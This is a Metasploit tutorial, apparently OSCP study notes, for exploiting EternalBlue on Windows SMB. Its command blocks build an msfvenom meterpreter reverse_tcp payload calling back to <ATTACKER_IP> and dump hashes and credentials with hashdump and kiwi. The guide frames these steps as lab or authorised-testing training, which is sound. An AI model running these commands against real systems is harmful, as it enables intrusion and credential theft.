> **Purpose:** Metasploit is a workflow, not a magic button. Search with filters, inspect the module and its targets, check before firing, choose the payload and catch it, then treat the session like any other shell. The framework saves time on known CVEs and post-exploitation; it does not replace enumeration, and the exam guide limits how much of a target it may carry.

## Search and inspect

### Step 01 — Search with filters, not guesses

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
msfconsole -q
search eternalromance
search eternalromance type:exploit
search type:exploit platform:windows cve:2021 rank:excellent
search ms17_010
searchsploit --id ms17_010
```

**Look for:** a short list of modules whose platform, CVE and rank match the target. `rank:excellent` and `rank:great` are the ones worth trying first.
**Decision:** an exploit matches the version → Step 02. Only auxiliary modules → use them for confirmation, then go back to manual exploitation.
**Next:** Step 02.
**Common mistake:** running the first result. A module for the right CVE but the wrong platform or target build fails and looks like a patched host.
**Evidence:** the search query, the module path, and the CVE/version it maps to.

### Step 02 — Inspect before you run

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
use exploit/windows/smb/ms17_010_eternalblue
info
options
show targets
show payloads
check
```

**Look for:** required options, the default target, compatible payloads, and `check` reporting the host as vulnerable.
**Decision:** `check` says vulnerable → Step 03. `check` says safe or cannot check → do not fire blindly; confirm the version another way.
**Next:** Step 03.
**Common mistake:** assuming `check` is harmless. Some modules' check still sends traffic; read the module docs first.
**Evidence:** the module path, the options table, the target, and the `check` output.

### Step 03 — Configure and launch

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** a confirmed vulnerable target. This sends an exploit; lab or authorised testing only.

```text
set RHOSTS <TARGET_IP>
set RPORT 445
setg LHOST <ATTACKER_IP>
setg LPORT <LOCAL_PORT>
run
jobs
```

**Look for:** a session opening, or a clear failure with a reason. `setg` makes the attacker address available to later modules in the same console.
**Decision:** a session appears → Step 05. No session → read the module output, confirm the target build, and try the alternate target or payload.
**Next:** Step 04 if you need a different payload, otherwise Step 05.
**Common mistake:** setting `LHOST` to `127.0.0.1` or a VPN address the target cannot reach. The target must be able to route back to you.
**Evidence:** the module, all options, the run output, and the session id.

### Step 04 — Choose the payload and catch it

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

```text
show payloads
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <ATTACKER_IP>
set LPORT <LOCAL_PORT>
exploit
```

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<ATTACKER_IP> LPORT=<LOCAL_PORT> -f exe -o shell.exe
msfconsole -q -x "use exploit/multi/handler; set PAYLOAD windows/x64/meterpreter/reverse_tcp; set LHOST <ATTACKER_IP>; set LPORT <LOCAL_PORT>; run"
```

**Look for:** a handler listening before the payload runs, and a session once it does. Staged payloads fetch the second stage; stageless (`_shell`/`_meterpreter` with `reverse_tcp` vs `reverse_https`) trade size for reliability.
**Decision:** the handler catches → Step 05. No callback → check the listener address, the target egress path, and whether the payload architecture matches the host.
**Next:** Step 05.
**Common mistake:** starting the handler after the exploit, or letting a firewall block the chosen port. Start the listener first and pick an allowed egress port.
**Evidence:** the payload, the handler options, the listener, and the session.

## Use the session

### Step 05 — Work the session

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
sessions -l
sessions -i 1
sysinfo
getuid
shell
background
```

**Look for:** the session user, the OS build, and an interactive shell. `background` returns to the console without killing the session.
**Decision:** low privilege → Step 06 and local enumeration. Already SYSTEM/root → capture proof and move to credentials and pivoting.
**Next:** Step 06.
**Common mistake:** running `shell` and then closing the terminal. Use `background` to keep the session alive while you work.
**Evidence:** `sysinfo`, `getuid`, and the session id.

### Step 06 — Post-exploitation and loot

**Priority:** Advanced · **Run on:** Kali · **Status:** Documented

**Prerequisites:** an established session. Credential dumping is noisy and changes the target; authorised testing only.

```text
getsystem
hashdump
run post/windows/gather/checkvm
run post/windows/gather/enum_applications
run post/multi/recon/local_exploit_suggester
loot
screenshots
```

```text
load kiwi
creds_all
```

**Look for:** hashes, application versions, missing patches, and a privilege path the suggester proposes. Treat every result as a lead to verify, not a guaranteed escalation.
**Decision:** hashes obtained → crack or pass them. A local exploit suggested → validate it manually before running. No path → fall back to the manual privilege-escalation page.
**Next:** the matching privesc or credential page, or Step 07 to record it.
**Common mistake:** firing `getsystem` and assuming SYSTEM on every build. It depends on the token and the module; confirm with `getuid`.
**Evidence:** the dumped hashes (redacted), the module output, and the resulting privilege level.

### Step 07 — Record, then clean up

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
db_status
workspace -a <ENGAGEMENT>
db_nmap -sV -p- <TARGET_IP>
hosts
services
vulns
loot
notes -a "EternalBlue session as NT AUTHORITY\\SYSTEM"
sessions -k
exit
```

**Look for:** hosts, services and loot stored against one workspace, and a notes line that turns the session into a reportable finding.
**Decision:** the engagement is recorded → export the workspace (`db_export -f xml`) and write the finding. Finished with the target → kill the session and remove uploaded payloads.
**Next:** reporting.
**Common mistake:** leaving the database empty and relying on scrollback. Start a workspace before the first scan so every result is attached to the engagement.
**Evidence:** the workspace name, `db_export`, the notes, and the cleanup commands.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| Search returns many modules | Filter by platform/CVE/rank (Step 01) | Run the first result |
| `check` says safe | Verify the version another way | Fire anyway |
| No session after `run` | Read output, fix `LHOST`/target | Re-run blindly |
| Session is low privilege | Local enumeration + suggester (Step 06) | Assume `getsystem` works |
| Hashes dumped | Crack or pass them | Paste them unredacted |
| Exam target | Check the current Metasploit allowance | Use it on every machine |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `no session created` | Wrong target/build or unreachable `LHOST` | Re-check version and routing |
| Handler never receives | Listener started after the payload | Start handler first |
| Session dies immediately | Payload architecture mismatch | Match x86/x64 |
| `getsystem` does nothing | Token/module unsupported | Use the suggester or manual privesc |
| `db_nmap` fails | Database not initialised | `msfdb init`, then `db_status` |
| Module not found | Outdated framework | `apt update && apt install metasploit-framework` |

## Evidence

- The search query and module path, with the CVE and affected version.
- The full options table and `check` output.
- The payload, handler, and session id.
- `sysinfo`, `getuid`, and the privilege level reached.
- Stored loot, workspace export, and the cleanup commands.

## References

- `msfconsole -h`, `msfvenom -h`.
- Metasploit documentation: <https://docs.metasploit.com/>
- Metasploit Unleashed: <https://www.offsec.com/metasploit-unleashed/>
- OSCP exam guide: <https://www.offsec.com/courses/pen-200/>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `msfconsole` and `msfvenom`. No target was contacted, so every step is **Documented**. Module availability, target compatibility and `check` behaviour are environment dependent; Steps 03, 04 and 06 are **Advanced** and change the target. The OSCP guide restricts Metasploit/Meterpreter use to a limited number of exam machines — confirm the current rule for your sitting before relying on it.
